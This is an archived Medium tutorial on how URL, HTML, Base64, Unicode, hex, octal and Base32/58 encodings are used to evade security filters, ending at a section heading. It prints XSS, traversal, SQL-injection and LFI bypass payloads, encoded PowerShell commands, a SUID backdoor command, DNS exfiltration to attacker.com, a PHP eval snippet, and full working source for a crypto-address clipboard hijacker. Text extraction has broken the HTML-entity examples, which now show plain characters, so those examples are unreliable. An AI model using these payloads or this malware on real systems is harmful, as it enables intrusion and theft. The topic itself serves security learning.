# Encoding Bypasses | Complete Guide

- **Source URL:** https://medium.com/@amrsmooke321/encoding-bypasses-complete-guide-438c1aaa6320?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260801191948/https://medium.com/@amrsmooke321/encoding-bypasses-complete-guide-438c1aaa6320
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13422 (id 13422)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Encoding Bypasses | Complete Guide

## Common Encoding Types in Security

### 1. URL encoding and double encoding:

URL encoding and double encoding are techniques used to ensure data is safely transmitted over the internet, but they are also frequently leveraged as obfuscation methods to bypass security filters like Web Application Firewalls (WAFs) or Intrusion Detection Systems (IDS).

When we say data is “safely transmitted,” it doesn’t necessarily mean “hidden from hackers” (that’s what encryption does). Instead, it means the data arrives intact, readable, and functional.

In the context of URL encoding, “safely” refers to two main things:

### **1. Preventing “URL Breaking” (Syntax Safety)**

The internet uses certain characters for specific jobs. These are called *Reserved Characters.*

- `?` starts a query string.
- `&` separates parameters.
- `#` points to a page fragment.
- `/` separates folders/paths.

The Problem: If you try to send a password or a search term that contains one of these characters *without* encoding it, the browser or server will get confused.

Example: You want to search for the phrase “Fish & Chips”.

- Unsafe URL:

`https://example.com/q=Fish & Chips`
- What happens: The server sees `q=Fish` and then thinks `&` is the start of a *new* piece of data. The "Chips" part gets lost or causes an error.

Safe URL:

`https://example.com?q=Fish%20%26%20Chips`
- `%20` is the space.
- `%26` is the ampersand.
- The server now reads this as one single, “safe” string.

### **2. Standardizing the Alphabet (Compatibility Safety)**

The internet was originally built on ASCII, a very old character set that only includes English letters, numbers, and a few symbols.

The Problem: If you want to send a character that isn’t in that basic set — like an emoji (🍕), a letter with an accent (é), or non-Latin characters (Ω) — the system might not know how to handle it.

- “Safe” Transmission: Encoding converts these complex characters into a string of basic ASCII characters (like `%F0%9F%8D%95`) that every server in the world, no matter how old, can understand and pass along without "breaking" or turning it into gibberish.

in a nutshell:

- Unsafe = The URL breaks, data is lost, or the server misinterprets the command.
- Safe = The data is “wrapped” in a format that guarantees it will reach the destination exactly as intended.

### What is URL Encoding?

URL encoding (also known as percent-encoding) is a mechanism for encoding information in a Uniform Resource Locator (URL). Since URLs can only contain a limited set of ASCII characters, any “unsafe” or reserved characters must be replaced.

- Mechanism: A character is replaced with a `%` followed by its two-digit hexadecimal equivalent from the ASCII set.

Examples:

- Space: `%20` or `+`
- Forward Slash (/): `%2F`
- Less Than (\<): `%3C`
- Dot (.): `%2E`

### What is Double Encoding?

Double encoding is the process of applying URL encoding to a string that is already encoded.

- Mechanism: The `%` character of an already encoded sequence (which itself has a hex value of `25`) is encoded a second time, turning `%` into `%25`.

Example:

- Original: `../`
- Single Encoded: `%2E%2E%2F`
- Double Encoded: `%252E%252E%252F` (the `%` becomes `%25`)

### How They Bypass Security Filters

Security bypasses occur when there is a discrepancy in how different layers of an application (a WAF vs. the backend server) handle decoding.

- Filter Blindness: A security filter may only perform one round of decoding. When it sees `%252E`, it decodes it once to `%2E`. Because `%2E` (a single dot) is often considered "safe" or non-malicious by simple filters, it passes through.
- Backend Execution: After passing the filter, the backend application or a secondary module may perform another round of decoding. This second pass turns `%2E` back into `.`, successfully reconstructing a malicious payload like `../` for a directory traversal attack.

### Common Targets:

- **Path Traversal:**

`%252E%252E%252F`
Using to bypass filters blocking `../`.

- **XSS:**

`%253Cscript%253E`
Using to sneak script tags past filters that only look for `<script>` or `%3Cscript%3E`.

- **SQL Injection:** Double encoding single quotes (`%2527`) to bypass simple quote-stripping filters.

### When to Use Them

URL Encoding: Should be used every time you programmatically build a URL that includes user-provided data or special characters (like spaces, `&`, or `#`) to ensure the URL remains valid and functional.

Double Encoding:

- In Development: Generally never intentionally used for standard application logic; it is often a sign of a bug where data is being decoded more times than necessary.
- In Security Testing: Penetration testers use it to probe for “normalization” vulnerabilities in filters and to test if an application is vulnerable to recursive decoding

## 2. HTML Encoding

HTML Encoding (also called HTML Entity Encoding) is a technique used to display characters in a browser that would otherwise be interpreted as part of the HTML code itself. It replaces special, reserved, or “unsafe” characters with a specific sequence starting with an ampersand (`&`) and ending with a semicolon (`;`).

### **How the Mechanism Works**

The browser is designed to look for characters like `<` and `>` to define the start and end of tags (e.g., `<div>`). If you want to literally display the text

"1 \< 2" on your page, the browser might get confused and think `< 2` is a broken HTML tag.

To solve this, you use HTML Entities:

- Less Than (`<`): Encoded as `<`
- Greater Than (`>`): Encoded as `>`
- Ampersand (`&`): Encoded as `&`
- Double Quote (`"`): Encoded as `"`
- Single Quote (`'`): Encoded as `'`

### **Why It Is Critical for Security (Bypassing Bypasses)**

While URL encoding is for safely sending data, HTML encoding is for safely displaying data. It is the primary defense against Cross-Site Scripting (XSS).

- Attack: If an attacker submits `<script>alert('Hacked!')</script>` as their username, and your website displays that username directly on the page, the browser will execute the code.
- Defense: By HTML-encoding that input, the browser receives `<script>...</script>`. It sees this as "plain text" and will literally print the words on the screen instead of running the script.

### **Bypass security filters**

HTML encoding can be used to bypass security filters and execute code by exploiting the “parsing discrepancy” between a security filter (like a WAF) and the browser. While filters often look for dangerous literal strings like `<script>` or `javascript:`**, *browsers automatically decode HTML entities in specific contexts***, reconstructing the malicious code *after* it has already passed the filter.

### **1. Obfuscating Keywords**

Many filters use a “blacklist” to block specific words like `javascript`, `alert`, or `eval`. Attackers can use HTML entity encoding to hide these keywords from the filter's simple text-matching.

- Standard Attempt (Blocked):

`<a href="javascript:alert(1)">`
- Encoded Bypass (Executed):

`<a href="javascript:alert(1)">`
The filter sees `j` (a harmless string) and lets it through. However, the browser's `href` attribute automatically decodes the entity into a `j`, reconstructing the full `javascript:` protocol and executing the code.

### **2. Breaking Out of Attributes (Event Handlers)**

If your input is reflected inside an existing HTML event handler (like `onclick`), you can use encoded characters to break out of a string and inject new JavaScript.

- Scenario:

`<button onclick="greet('CONTROLLABLE_DATA')">`
- The Problem: The application may block or escape literal single quotes (`'`) to prevent you from ending the `greet('` string.
- The Bypass: Submitting

`');alert(1);//`
The filter may ignore `'` because it isn't a literal quote. However, the browser decodes the attribute value first before passing it to the JavaScript engine, effectively turning your input into `');alert(1);//`, which terminates the original function and starts your own.

### **3. Exploiting Leading Zeros**

Some security filters are “stupid” and only look for standard decimal encoding (like `j`). However, the HTML specification allows for any number of leading zeros in numeric entities.

The idea of leading zeros in HTML encoding is a form of obfuscation that exploits the “forgiveness” of web browsers.

In HTML, you can represent characters using their decimal (numeric) codes. For example, the letter `j` is `j`. However, the HTML specification allows you to pad that number with as many zeros as you want.

### **The Core Concept: “Padding”**

To a browser, `j` and `j` are identical. They both represent the letter `j`.

Think of it like writing a check or a serial number: `106` is the same value as `000106`. Browsers are designed to be "robust," meaning they try to render content even if it's slightly weird or non-standard, so they simply strip away the extra zeros.

### Why this bypasses Security Filters

Security filters (like WAFs) often use Regex (Regular Expressions) or simple “string matching” to find dangerous patterns.

If a security developer writes a filter to block `javascript:`, they might include a check for the encoded version:

- The Filter’s logic: “Does this input contain `j`?"
- The Attacker’s payload:

`<a href="javascript:alert(1)">`
The filter looks for the exact string `j`. Because of the extra zeros, it doesn't see a match. It thinks, *"This is just a random string of numbers,"* and lets it through.

### The “Parser Discrepancy”

The success of this bypass relies on the difference between how the Filter reads the code and how the Browser reads the code:

The Filter reads it literally. It sees a long, strange string of numbers and doesn’t “decode” it properly because it doesn’t recognize the non-standard padding.

The Browser is smarter (or more lenient). When it renders the page, its HTML parser sees the `&#` and the `;`, ignores the leading zeros, and reconstructs the character `j`.

Variation: Hexadecimal Padding

This also works with hexadecimal encoding (which starts with `&#x`).

- Standard Hex: `j` (the letter `j`)
- Padded Hex: `j`

Summary:

Leading zeros are used to inflate the payload size and change the string pattern. It turns a “known-bad” signature into an “unknown” one, effectively hiding the malicious intent from simple security scanners while remaining perfectly functional for the victim’s browser.

## 3. Base64 Encoding:

Base64 is a binary-to-text encoding scheme that converts any data — whether it’s an image, a PDF, or a piece of software — into a safe, printable format consisting of 64 specific characters.

### What It Is

At its core, Base64 is a way to represent complex binary data (0s and 1s) using a “safe” alphabet.

- The Alphabet: It uses A–Z, a–z, 0–9, +, and /.
- The Math: Computers usually process data in 8-bit bytes. Base64 breaks that data into 6-bit chunks.
- each chunk maps perfectly to one of the 64 characters in its alphabet.
- The Padding: If your data doesn’t divide evenly into these chunks, it uses equal signs (=) at the end as “padding” to fill the space.

Every single possible 6-bit combination has a unique character assigned to it in a fixed table, called the ***Base64 Index Table*.**

### The “Perfect Mapping”

- The Combinations: In binary, a 6-bit chunk (e.g., `010101`) has exactly 64 possible combinations (2 to power of 6). These represent decimal numbers from 0 to 63.
- The Table: Base64 defines an “alphabet” of exactly 64 characters.
- The Conversion: Because the number of possible bit combinations (64) exactly matches the number of characters in the alphabet (64), there is no guesswork. Each unique binary pattern points to exactly one character.

The following chart shows how these 6-bit binary patterns are converted into their Base64 equivalents:

### Steps of “Mapping”

To turn data into a Base64 string, the computer follows these steps:

- Step 1: It takes your original data and writes it as one long string of 0s and 1s.
- Step 2: It cuts that string into 6-bit chunks.
- Step 3: It treats each chunk as a number (index) and looks up the character in the table above.
- *Example*: If a chunk is `000000`, it becomes the character 'A'. If it is `111111`, it becomes '/'.

### Why we use 6 bits instead of 8 bits like a normal byte?

In a nutshell: **To stay “safe.”**

If we used all **8 bits**, we’d be sending raw binary. Many systems (like old email servers) would see those “invisible” binary characters and think they were commands to **stop, delete, or break** the file.

We shrink the chunks to **6 bits** because $2⁶ = 64$. This allows us to map every piece of data to a small, “safe” group of **64 printable characters** (A-Z, a-z, 0–9, +, /) that every computer system understands as harmless text.

**The catch:** Because you’re squeezing 8-bit data into 6-bit boxes, your file gets about **33% larger**, but it’s guaranteed to arrive without being corrupted.

### Its Purpose

The primary goal is compatibility, not security.

- Data Integrity: Many older systems (like email) were designed to handle only plain text. If you try to send a “raw” binary image, these systems might misinterpret certain bytes as control commands (like “delete” or “stop”), corrupting the file.
- Safe Passage: Base64 “camouflages” binary data as standard text so it can travel through these systems without being touched or “broken” by the network

### Where is it used?

- Email Attachments: This was its first major use. Images and PDFs are encoded into Base64 to be sent via the text-heavy SMTP protocol.
- Web Development:
- Data URIs: Embedding small images or icons directly into HTML or CSS code (e.g., `<img src="data:image/png;base64,...">`) to save on server requests.
- JSON/APIs: Since JSON is a text format, any binary data sent to an API (like a profile picture upload) must be Base64 encoded first.
- Authentication: Basic Auth encodes `username:password` into a Base64 string for the HTTP header. your credentials look like `Authorization: Basic dXNlcjpwYXNz`.
- Digital Certificates: SSL/TLS certificates (the “lock” icon in your browser) are often stored and shared in Base64 format.
- Cookies: Developers often store session data or user preferences as Base64 strings.
- SAML / Web Tokens: JWTs (JSON Web Tokens) are three Base64 strings separated by dots.
- Hidden Form Fields: Websites may hide “state” or “price” data in Base64 fields.
- PowerShell Commands: Admins use it to run complex scripts without worrying about quote marks breaking the command line.

### How Attackers Use It

Attackers love Base64 because it provides easy obfuscation — making something dangerous look boring.

- Evasion: Security filters often look for “signatures” of malware (specific binary patterns). By encoding a virus into Base64 text, the attacker changes that signature, allowing the malware to slip past antivirus scanners.

If a WAF blocks the word `system('whoami')`, you encode it.

- Raw: `system('whoami')` (Blocked)
- Base64: `c3lzdGVtKCd3aG9hbWknKQ==` (Passed)
The WAF sees the second string as harmless text.
- HTML Smuggling

You want to send a victim a malicious `.exe`, but the email gateway blocks all `.exe` files.

- The Attack: You embed the `.exe` as a giant Base64 string inside a harmless-looking `.html` file.
- The Result: When the victim opens the HTML, a small JavaScript snippet decodes the Base64 and “reassembles” the `.exe` inside the victim's browser, bypassing the email filter entirely.
- Living off the Land (PowerShell)

PowerShell has a built-in flag: `-EncodedCommand`.

You can take a 50-line malicious script, Base64 it, and run it as a single line:

`powershell.exe -e JABjID0AIABOAGUAdwAtAE8AY...`
This hides the commands from the process list and simple log monitors.

- Data Exfiltration: When stealing data, attackers might encode it into Base64 before sending it to their server. This helps the stolen data blend in with normal web traffic.

Imagine you find an LFI (Local File Inclusion) vulnerability on a website. You want to read the server’s `config.php` file because it likely contains the database password.

### The “Direct” Way (That Fails)

If you try to grab a file normally, it looks like this:

`http://victim.com/view.php?page=../../config.php`
Why this fails :

- The Guard: The WAF sees `../` and immediately knows you are trying to leave the allowed folder (Directory Traversal). It blocks you.
- The Execution: Even if you get past the WAF, the server sees `.php` and tries to run the code inside. You want to read the code (the passwords), but the server just gives you a blank screen because it's running the script in the background.

### The “Base64 Wrapper” Way (The Bypass)

This is a famous PHP trick used in pen-testing to “smuggle” the file content out as text.

The Payload:

`http://victim.com/view.php?page=php://filter/convert.base64-encode/resource=config.php`
What happens :

1. Bypass: The WAF looks at the URL. It doesn’t see any dots `.` or slashes `/` in the filename. It sees `php://filter`. Many older or poorly configured WAFs don't realize this is a command to encode the file, so they let it pass.
2. The Encoding: The server starts to open `config.php`. But because of the `convert.base64-encode` command, the server "wraps" the file in Base64 before it can execute.
3. The Result: Since Base64 is just plain text, the server doesn’t “run” it. It just prints the encoded text to your screen.

You see this in your browser:

`PD9waHAgZXZhbCgkX1BPU1RbJ2NtZCddKTsgPz4...`
The Win:

You copy that “gibberish,” paste it into a decoder, and you see the raw PHP code, including the database passwords.

## 4. Unicode Encoding:

Unicode is the universal “phonebook” of every character ever used in human history — from the letter “A” and ancient Egyptian hieroglyphs to the modern “🚀” emoji.

### What It Is

At its most basic level, Unicode is a standardized catalog. It assigns a unique number, called a Code Point, to every character.

- The Problem It Solved: Before Unicode, different countries used different “Code Pages” (like ASCII for English or Shift-JIS for Japanese). If you sent a file from France to Japan, the bytes might be interpreted using the wrong table, turning your text into “mojibake” (garbage text).
- The Code Point: Every character has a “name” like `U+0041` (the letter A) or `U+1F60A` (😊).
- The Encodings: Unicode is the *list*, but you still need a way to turn those numbers into 0s and 1s. This is where UTF-8 comes in — it’s a “variable-width” system that uses 1 byte for English but up to 4 bytes for complex symbols.

### Its Purpose

The goal is universal compatibility. It ensures that no matter what device, operating system, or language you use, text looks exactly the same everywhere. It allows a single document to contain English, Arabic, and math symbols simultaneously without breaking.

### Where It Is Used

- The Modern Web: Over 98% of websites use UTF-8 (Unicode).
- Operating Systems: Windows, macOS, and Linux use Unicode internally to name files and display menus.
- Programming: Languages like Python, Java, and Swift treat strings as Unicode by default.
- International Domain Names (IDN): Allowing websites to have names in non-Latin scripts, like `.рф` or `.中国`.

### How Attackers use it

For a pen-tester, Unicode is not just a character set — it is a massive, complex attack surface full of logic flaws. While ASCII has only 128 characters, Unicode has over 1.1 million.

This sheer size creates “blind spots” in security filters that can’t account for every possible way to represent a character.

Because Unicode is so flexible, many different code points look exactly the same to the human eye but are treated differently by the computer.

Attackers exploit the fact that Unicode is visually deceptive, what you see is not always what the computer sees.

### Homograph Attacks (Visual Deception)

This is the most famous use. Attackers swap a standard Latin letter for a visually identical character from another script.

- Target: `apple.com` (Latin 'a' is `U+0061`)
- Attack:

`xn--pple-43d.com`
Displays as `аpple.com` using Cyrillic 'а', `U+0430`.

- Outcome: The victim sees a legitimate-looking URL with a green padlock, but they are on a completely different server.

xn — pple-43d.com is a classic example of a phishing domain :

- What it does: It uses Punycode to convert non-Latin characters (Unicode) into an ASCII-compatible format (`xn--...`) that the internet's domain system (DNS) can read.
- The Trick: The domain uses a Cyrillic letter “а” (U+0430) instead of the Latin letter “a” (U+0061). To the human eye, this looks nearly identical to `apple.com`, but the browser sees it as a completely different address.
- Purpose: The goal is to trick users into believing they are visiting the legitimate Apple website, usually to steal credentials (usernames/passwords) or credit card information.
- Browser Protection: modern browsers (Chrome, Firefox, Safari) have introduced defenses against this. Browsers may display the `xn--` Punycode version instead of the rendered Cyrillic version to warn you.

### Normalization Bypasses (The “Special K” Attack)

Applications often “normalize” text to make it consistent (e.g., converting everything to uppercase or stripping accents).

- The Payload: The character ‘K’ (Kelvin sign, `U+212A`) is NOT a standard 'K'.
- The Bypass: If a filter blocks the letter `K`, it won't see it in `K`. But after the filter, the application might "normalize" the Kelvin sign into a standard `K`, re-creating your malicious command (like `SELECT`).
- SQLi Example: Using a “Fullwidth Apostrophe” (`U+FF07`) to bypass a filter that only looks for standard single quotes (`'`). Once normalized, it becomes a functional SQL injection quote.

### Invisible Characters (The “Ghost” Payload)

Unicode contains “zero-width” characters that are completely invisible.

- The Attack: An attacker can inject

`script alert(1)`
- The Result: The WAF looks for `scriptalert` or `script alert` and finds nothing. However, the browser or an AI model (like an LLM) may ignore the invisible space and execute the command anyway.

## 5. Hex Encoding:

Hexadecimal (or Hex) is a “base-16” numbering system. It acts as the ultimate middleman between the messy 0s and 1s of a computer and the human brain.

### What It Is

While we use Base-10 (0–9), Hex uses Base-16. It uses digits `0-9` and letters `A-F`.

Math: Each Hex digit represents exactly 4 bits (a “nibble”). Two Hex digits represent 8 bits (1 Byte).

The Translation:

- `A` = 10, `B` = 11 ... `F` = 15.
- The byte `255` in decimal is `FF` in Hex.
- The letter `A` (ASCII 65) is `41` in Hex.

### Its Purpose

The primary purpose is human readability.

- Binary is too long: The number 255 in binary is `11111111`. In Hex, it’s just `FF`.
- Alignment: Because Hex maps perfectly to bytes, it’s much easier for a programmer to look at `0x4A 0x66` than a string of sixteen 1s and 0s.
- Standardization: Most low-level computer data (memory addresses, colors, machine code) is naturally grouped into bytes, making Hex the most logical way to display it.

Hex is the “perfect fit” for how computers actually store information.

**1. The 8-Bit Rule**

Computers think in bytes, and 1 byte is always 8 bits.

If you use Decimal (0–9) to look at a byte, the numbers are messy (0 to 255 ). If you use Binary, they are too long (00000000 to 11111111).

**2. The Clean Split**

Hex is “Standardized” because one Hex digit represents exactly 4 bits (half a byte).

- 4 bits (called a “nibble”) = 1 Hex character (0 - F ).
- 8 bits (1 full byte) = 2 Hex characters (e.g., `A4` or `FF`)

**3. Why it’s “Logical”**

Because of this 2-for-1 relationship, Hex acts like a clean grid for computer memory.

- Colors: A color is usually 3 bytes (Red, Green, Blue). In Hex, that is exactly 6 characters (`#RRGGBB`). It never fluctuates in length.
- Memory: If a computer address is 4 bytes long, a programmer knows instantly it will be exactly 8 Hex characters.

In short: Hex is used because it preserves the boundaries of a byte. You can look at a long string of Hex and know that every two characters is exactly one “piece” of data.

Let’s look at the exact same “piece” of data (one byte) in three different ways.

Imagine we have the number **165**. Here is how a computer, a math teacher, and a programmer see it:

```
Format    Representation   Why it’s hard/easy for humans
Binary    10100101 Hard.   Too many digits. Easy to lose your place.
Decimal   165 Hard.        Doesn't tell you anything about the "bits" inside.
Hex       A5 Perfect.      It’s short, and it splits the byte right down the middle.
```
### Why Hex “A5” is so logical

Look at what happens when we split that 8-bit byte into two 4-bit “nibbles”:

1. The Left Side: `1010` is the number 10, which in Hex is `A`.
2. The Right Side: `0101` is the number 5, which in Hex is `5`.
3. Put them together: `A5`.

If you see a Hex code like `FF00`, you immediately know:

- It is 2 bytes of data.
- The first byte is `FF` (all 1s in binary).
- The second byte is `00` (all 0s in binary).

In Decimal, that same data would be `65280`. Looking at `65280`, you have no clue where the first byte ends and the second one begins. It's just a big lump of a number.

In a nutshell: Hex is used because it honors the “walls” of the byte. Every 2 characters is 1 byte. Period.

### Where It Is Used

- Web Design (Colors): CSS hex codes (e.g., `#FF5733`). The first two digits are Red, the next two are Green, and the last two are Blue.
- MAC Addresses: Every network card has a unique hardware ID written in Hex (e.g., `00:1A:2B:3C:4D:5E`).
- Memory Addresses: When a computer program crashes, the “Error at `0x0045F2`" you see is a Hex location in your RAM.
- Debugging (Hex Editors): Software engineers use Hex editors to look at the “raw” contents of a file (like an `.exe` or `.jpg`) to see exactly what bytes are inside.

As a pen-tester, you’ll run into Hex in these core areas:

- File Signatures (Magic Bytes): The first few bytes of a file tell you what it is.
- `4D 5A` = An `.exe` file.
- `89 50 4E 47` = A `.png` file. (If you see these in a text file, it’s a smuggled image).
- Memory Addresses: When using a debugger (like x64dbg or GDB), all memory locations (where passwords or keys are stored) are shown in Hex (e.g., `0x00401000`).
- URL Encoding: As we discussed, `%20` is just the Hex value `20` (Space) with a percent sign in front.

In a nutshell, we use Hex because it is the only system that perfectly aligns with how computer memory is built.

Because of this “perfect fit,” Hex acts like a ruler for data. If you see 10 Hex characters, you know with 100% certainty you are looking at exactly 5 bytes of data.

Decimal can’t do this (the numbers get longer or shorter), and Binary is too long for humans to read without getting a headache. Hex is the “Goldilocks” zone: short enough for humans, but mathematically precise for the computer.

### How do Attackers use it (Evasion & Exploitation)

Like Base64, Hex is a favorite tool for hiding in plain sight.

### Payload Obfuscation

Attackers often encode malicious scripts (like JavaScript) into Hex strings. A browser will execute `\x61\x6c\x65\x72\x74` just like the word `alert`, but simple security scanners looking for the word "alert" might miss it.

### Bypassing Signature-Based WAFs

WAFs often look for “human” strings. By converting your payload to Hex, you change its signature entirely.

- Payload:

`SELECT * FROM users`
- Hex Version:

`53 45 4C 45 43 54 20 2A 20 46 52 4F 4D 20 75 73 65 72 73`
Many databases (like MySQL) allow you to pass queries as Hex. The WAF sees a string of numbers, but the database runs the SQL command.

### Shellcode Injection

When exploiting a Buffer Overflow, you can’t just type “open a shell.” You have to send the CPU-specific instructions in raw binary. Since you can’t “type” binary, you write it in Hex.

- Example:

`\x31\xc0\x50\x68\x2f\x2f\x73\x68...`
This “Hex string” is injected into memory, and the CPU executes it as machine code to give you a reverse shell.

### NOP Sleds

Attackers use the Hex value `\x90` (the "No Operation" instruction). If they don't know the exact memory address to jump to, they create a giant "slide" of `\x90` bytes. If the CPU lands anywhere on that slide, it just slides down until it hits the actual malicious payload.

### Obfuscating JavaScript

Attackers can hide scripts inside `eval()` functions using Hex:

`eval("\x61\x6c\x65\x72\x74\x28\x31\x29")`
To a basic filter, this looks like a random string. To the browser, it is `alert(1)`.

Summary :

- Look for strings starting with `0x` or `\x`, or blocks of `0-9 A-F`.
- Use a Hex Editor (like HxD) to look inside files. If a `.jpg` has a bunch of `\x3c\x73\x63\x72\x69\x70\x74\x3e` (Hex for `<script>`) at the end, it’s a Polyglot attack.
- Hex is the “DNA” of the file. If you change one Hex byte in an authentication cookie, you might change `user_id=1` to `user_id=0` (Admin).

## 6. Octal-Encoding:

Octal is a Base-8 numbering system. If Hex is the king of modern 8-bit computers, Octal is the “vintage” system that survived because it’s perfect for specific types of computer permissions.

### What It Is

Octal uses only eight symbols: 0, 1, 2, 3, 4, 5, 6, and 7.

- The Math: One Octal digit represents exactly 3 bits.
- The Difference: Unlike Hex (which maps to 4 bits), Octal maps to 3. This means it doesn’t align perfectly with a standard 8-bit byte (you’d need 2.66 digits to make a byte), which is why it fell out of favor for general use.
- The Notation: In code, Octal is usually signaled by a leading zero (e.g., `0755`) or `\o`.

### Its Purpose

Its main purpose today is grouping bits into threes.

Back in the 1960s, many computers (like the PDP-8) used 12-bit, 24-bit, or 36-bit words. Since these are all divisible by 3, Octal was the most logical way to read them. Today, it persists because it perfectly fits Unix file permissions, which are organized in groups of three (Read, Write, Execute).

Linux/Unix Permissions: This is its biggest “modern” home. If you’ve ever seen `chmod 777` or `755`, that is Octal.

- 7 (Binary `111`) = Read, Write, and Execute.
- 5 (Binary `101`) = Read and Execute only.

### Trojan Horse (Linux Permissions)

In Linux, Octal is the language of power. Attackers use it to create “backdoors.”

`chmod 4777 /tmp/malware`
The “4” is the secret: In Octal, `777` means everyone can read/write/delete the file. But the leading `4` stands for the **SUID** bit.

- The Result: When a normal, low-level user runs this file, the computer runs it with Root (Admin) privileges. It’s like a regular person putting on a general’s uniform and being obeyed by the whole army.

### PowerShell Script

Attackers often use Base64 to hide an entire Hex/Octal attack. It looks like this in a real-world hack:

`powershell.exe -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA...`
Inside that garbled Base64 text is often a string of Hex code:

`0x4D 0x5A 0x90 0x00...` (This is Hex for a Windows executable file).

The Attack Chain:

1. Base64 hides the Hex.
2. Hex hides the Malware.
3. The Computer decodes both instantly and runs the virus.

## 7. Base32 and Base58 Encoding:

Base32 and Base58 are the “human-friendly” versions of binary-to-text encoding. While Base64 was built for computer speed and compatibility, these two were built to reduce human error when reading, typing, or speaking data.

### Base32: The “Case-Insensitive” Standard

### What It Is

Base32 breaks data into 5-bit chunks. Because 2⁵=32, it uses a 32-character alphabet: **A–Z and 2–7.**

- The Alphabet: It excludes `0`, `1`, `8`, and `9` to avoid confusion with `O`, `I`, `B`, and `g`.
- Case-Insensitivity: Since it only uses uppercase letters, it doesn’t matter if you type “apple” or “APPLE” — the data remains the same.

### Where It’s Used

- Google Authenticator (TOTP): Those 16-character setup keys for 2FA are Base32. They are easy to type into a phone without worrying about lowercase letters.
- Tor Onion Addresses: `.onion` links are Base32 strings. Since domain names are case-insensitive, Base32 is the perfect fit.
- QR Codes: Base32 is highly efficient for the “alphanumeric” mode in QR codes, allowing more data to be packed into a smaller, scannable image.

### Base58: The “Visual Safety” Standard

### What It Is

Base58 was created by Satoshi Nakamoto for Bitcoin. It is not based on power-of-two math like Base64 (6-bit) or Base32 (5-bit). Instead, it uses a complex division method to map data to 58 characters.

- The Alphabet: It removes all “ambiguous” characters: `0` (zero), `O` (capital o), `I` (capital i), and `l` (lowercase L). It also removes non-alphanumeric symbols like `+` and `/`.
- Visual Integrity: This ensures that if you look at a wallet address, there is zero chance of misreading a `1` for an `l`.

### Where It’s Used

- Cryptocurrency Addresses: Bitcoin and Ripple use Base58 to make wallet addresses short, distinct, and safe for double-clicking (since there are no symbols to break the selection).

- IPFS (InterPlanetary File System): Uses Base58 for content hashes to make file links more legible.

To see how attackers use Base32 and Base58, wehave to look at where they are *usually* found (like 2FA keys and crypto wallets) and how attackers “poison” those areas.

### Base32: The “DNS Smuggler”

Because DNS (the system that turns names like `google.com` into IPs) is case-insensitive, it can’t handle Base64 (where `a` and `A` are different). Attackers use Base32 to steal data through DNS queries.

- Scenario: An attacker has infected a computer and wants to steal a file named `passwords.txt`, but the firewall blocks all file uploads.
- Attack: The malware breaks the file into Base32 chunks and “asks” for the IP address of a fake domain.

Instead of uploading a file, the malware makes thousands of “lookups” like this:

```
://attacker.com
://attacker.com
://attacker.com
```
The firewall thinks the computer is just browsing the web. But the attacker’s server logs these requests, strips off `.attacker.com`, and decodes the Base32 to get the password file back.

### Base32: Hiding “One-Liners” in Scripts

Attackers use Base32 to hide malicious commands inside scripts that look like they are just handling “Configuration Keys” or “Tokens.”

PHP Malware:

A security scanner looks for `eval(base64_decode(...))`. To bypass this, the attacker uses Base32:

```
// The scanner thinks this is just a 2FA setup key
$key = "MZXW6YTBPAWWS43FPB2GQZJA"; 
// But this hidden function decodes it into "system('whoami')"
eval(base32_decode($key));
```
### Base58: The “Address Swap” (ClipBankers)

Base58 is the standard for Bitcoin addresses. Because these addresses are long and hard to memorize, users almost always Copy and Paste them.

- Scenario: You want to send 0.1 BTC to a friend.
- Attack: You have a piece of malware on your PC called a “ClipBanker.”

1. You copy your friend’s address: `1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa`
2. The malware detects a **Base58** string in your clipboard.
3. In milliseconds, it swaps your friend’s address for the attacker’s address.
4. You press “Paste” and “Send.”

- What you copied: `1A1zP1eP5QG...` (Friend)
- What you pasted: `3J98t1WpEZ7...` (Attacker)
- Why it works: To the human eye, both are just messy Base58 strings. Most people don’t double-check every single character, so they accidentally send the money to the attacker.

In the real world, a ClipBanker (or “Clipper”) is surprisingly simple. It doesn’t need to be complex; it just needs to be fast and silent.

Most real-world samples follow a three-step loop that runs every 300 to 1,000 milliseconds:

1. Monitor: Quietly check the clipboard for any new text.
2. Match: Use Regular Expressions (Regex) to see if that text looks like a Bitcoin or Ethereum address.
3. Swap: If it matches, immediately overwrite the clipboard with the attacker’s own address.

While professional malware is often written in C++ or hidden inside obfuscated Python scripts, the logic almost always looks like this:

```
import pyperclip  # Common library to read/write clipboard
import re         # Library for Regular Expressions (patterns)
import time
# Attacker's addresses
MY_BTC = "bc1qattackeraddress..."
MY_ETH = "0xattackeraddress..."
def clip_banker():
    while True:
        # 1. READ the current clipboard
        current_text = pyperclip.paste()
        # 2. MATCH - Does it look like a Bitcoin address?
        # (Starts with 1, 3, or bc1, followed by 25-60 characters)
        if re.match(r"^(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,59}$", current_text):
            # 3. SWAP - Replace it instantly
            pyperclip.copy(MY_BTC)
        # Match for Ethereum (Starts with 0x followed by 40 hex chars)
        elif re.match(r"^0x[a-fA-F0-9]{40}$", current_text):
            pyperclip.copy(MY_ETH)
        time.sleep(0.5) # Wait half a second and repeat
```
Attackers don’t just leave a file named `malware.py` on your desktop. They use the following tricks:

- Obfuscation: The script is often encoded in a massive Base64 string. To a human or simple scanner, it looks like a long wall of gibberish text.
- Address Spoofing (The “Laplas” Method): Advanced clippers like [Laplas Clipper](https://softech.my/new-clipboard-hijacker-replaces-crypto-wallet-addresses-with-lookalikes/) don’t just use one address. They connect to a server that generates a new address that starts and ends with the same characters as the one you copied. This tricks users who only check the first and last few digits.

Pen-test Use: If a Base64 payload is getting caught because of its `=` padding or `/` signs, an attacker might switch to Base32 or Base58 to stay "under the radar" of simple scanners.

### POV: Why malware is written in “C/C++” ?

Professional malware authors choose C++ (and its sibling C) for three main reasons: Control, Stealth, and Speed.

Think of C++ as a “manual transmission” car. It’s harder to drive than an “automatic” (like Python or Java), but it allows the driver to do things the automatic simply won’t let you do.

### 1. No “Baggage” (Low Dependency)

